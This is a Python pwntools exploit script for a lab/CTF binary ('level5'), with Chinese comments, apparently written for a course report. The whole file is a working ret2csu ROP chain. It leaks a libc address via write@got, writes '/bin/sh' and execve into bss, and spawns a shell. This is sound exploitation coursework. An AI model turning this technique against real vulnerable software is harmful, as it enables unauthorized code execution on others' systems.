#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A - 07 level5 (hitcon) ret2__libc_csu_init  (中级题，报告主角)
保护：64 位，NX 开启，无 system/@/bin/sh，无可用的 pop rdx/pop rsi 这类 gadget。
利用：__libc_csu_init 中的通用 gadget（csu_end 六个 pop + csu_front 的 call [r12+rbx*8]）
      控制 rdi/rsi/rdx 三个参数，依次：
        1) write(1, write@got, 8)   泄露 libc 中 write 的真实地址
        2) read(0, bss, 16)         把 execve 地址与 "/bin/sh\0" 读入 bss
        3) execve(bss+8, 0, 0)      以 bss 上的函数指针调用 execve 拿 shell
运行：题目配套 libc 为 glibc 2.23，用 ld-2.23 加载器 + 同目录 libc.so.6 启动，
      保证泄露到的偏移与 level5_libc.so 一致（系统 2.39 偏移不匹配）。
"""
from pwn import *

context(arch='amd64', os='linux', log_level='info')

elf  = ELF('./level5')
libc = ELF('./libc.so.6')          # = level5_libc.so (glibc 2.23)

write_got  = elf.got['write']
read_got   = elf.got['read']
main_addr  = elf.symbols['main']
bss_base   = elf.bss()
csu_front  = 0x400600
csu_end    = 0x40061a
offset     = 0x88                   # buf[128] + 保存 rbp(8)

# 用 2.23 的动态链接器加载，使运行时 libc 与 libc.so.6 一致
argv = ['./ld-linux-x86-64.so.2', '--library-path', '.', './level5']


def csu(rbx, rbp, r12, r13, r14, r15, last):
    """构造一次 __libc_csu_init 通用调用：call [r12+rbx*8]，参数 rdi=r15, rsi=r14, rdx=r13。"""
    payload  = b'A' * offset
    payload += p64(csu_end)
    payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    payload += p64(csu_front)
    payload += b'B' * 0x38           # 6 个 pop + add $0x8 消耗的 0x38 字节
    payload += p64(last)
    io.send(payload)
    sleep(0.3)


io = process(argv)
io.recvuntil(b'Hello, World\n')

# ---------- 第 1 步：write(1, write@got, 8) 泄露 write 地址 ----------
csu(0, 1, write_got, 8, write_got, 1, main_addr)
write_addr = u64(io.recv(8))
log.info('leak write = %#x', write_addr)

libc_base  = write_addr - libc.sym['write']
execve_addr = libc_base + libc.sym['execve']
binsh_bss   = bss_base + 8
log.info('libc base = %#x', libc_base)
log.info('execve    = %#x', execve_addr)

# ---------- 第 2 步：read(0, bss, 16) 读入 execve 地址 + "/bin/sh\0" ----------
io.recvuntil(b'Hello, World\n')
csu(0, 1, read_got, 16, bss_base, 0, main_addr)
io.send(p64(execve_addr) + b'/bin/sh\x00')

# ---------- 第 3 步：execve(bss+8, 0, 0) 拿 shell ----------
io.recvuntil(b'Hello, World\n')
csu(0, 1, bss_base, 0, 0, binsh_bss, main_addr)

io.sendline(b'id')
io.sendline(b'echo ===PWNED_level5_ret2csu===')
print(io.recvall(timeout=8).decode('latin-1', errors='replace'))
